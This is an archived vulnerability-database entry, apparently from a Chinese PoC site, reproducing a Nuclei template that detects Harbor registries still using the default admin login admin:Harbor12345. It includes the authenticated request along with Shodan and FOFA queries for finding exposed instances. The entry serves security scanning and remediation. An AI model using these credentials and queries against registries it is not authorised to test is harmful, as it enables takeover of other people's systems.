---
title: 'harbor-default-login: Harbor Registry - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: goharbor
product: Harbor Registry
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/harbor-registry-default-login.yaml
biupoc_url: https://poc.biu.life/ti/B1pcRdv1CSzF9sHrBG7GgUdmWFvATY8RYI38aBM7zhxavghH6AaWnCA8I-ltEGm1bngcnJqTkCK1q_AVZKmbKeevFhTW9E5KmV7SguFgVXR9Lw
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://github.com/goharbor/harbor-helm/issues/589
- https://goharbor.io/docs/2.0.0/install-config/configure-yml-file/
- https://github.com/goharbor/harbor/issues/21981
- https://goharbor.io/docs/1.10/install-config/run-installer-script/
- https://goharbor.io/docs/2.5.0/install-config/configure-yml-file/
- https://github.com/goharbor/harbor-helm/issues/565
- https://github.com/goharbor/harbor/issues/22925
- https://goharbor.io/docs/1.10/install-config/configure-yml-file/
---

# harbor-default-login: Harbor Registry - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B1pcRdv1CSzF9sHrBG7GgUdmWFvATY8RYI38aBM7zhxavghH6AaWnCA8I-ltEGm1bngcnJqTkCK1q_AVZKmbKeevFhTW9E5KmV7SguFgVXR9Lw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Harbor Registry
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

Detected: The Harbor container registry was found to be using default administrator credentials (admin:Harbor12345). An attacker could have gained full administrative access to manage registries, projects, users, and stored container images.

## PoC

```yaml
id: harbor-default-login

info:
  name: Harbor Registry - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected: The Harbor container registry was found to be using default administrator credentials (admin:Harbor12345). An attacker could have gained full administrative access to manage registries, projects, users, and stored container images.
  reference:
    - https://goharbor.io/docs/1.10/install-config/run-installer-script/
    - https://goharbor.io/docs/latest/administration/managing-users/
  metadata:
    verified: true
    max-request: 2
    vendor: goharbor
    product: harbor
    shodan-query: 'http.title:"Harbor"'
    fofa-query: 'title="Harbor"'
  tags: harbor,default-login,auth,registry,vuln

variables:
  username: "admin"
  password: "Harbor12345"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /api/v2.0/systeminfo HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains(body, "auth_mode")'
        condition: and

  - raw:
      - |
        GET /api/v2.0/users/current HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ":" + password)}}
        Accept: application/json

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"username\"", "\"admin\"", "\"sysadmin_flag\"")'
        condition: and
# digest: 4b0a00483046022100ed560f941b56c4cd0037c6b723593c5eb470e50915f06c7093f301dd94229d7c02210084a5e073178e3dad8148f582127c4a214734328c00cd768a222bb5c2bef7da2c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_harbor-default-login-harbor-registry-default-admin-credentials.yaml`](../../pocs/2026/2026_harbor-default-login-harbor-registry-default-admin-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/harbor-registry-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.1
- https://github.com/goharbor/harbor-helm/issues/589
- https://goharbor.io/docs/2.0.0/install-config/configure-yml-file/
- https://github.com/goharbor/harbor/issues/21981
- https://goharbor.io/docs/1.10/install-config/run-installer-script/
- https://goharbor.io/docs/2.5.0/install-config/configure-yml-file/
- https://github.com/goharbor/harbor-helm/issues/565
- https://github.com/goharbor/harbor/issues/22925
- https://goharbor.io/docs/1.10/install-config/configure-yml-file/
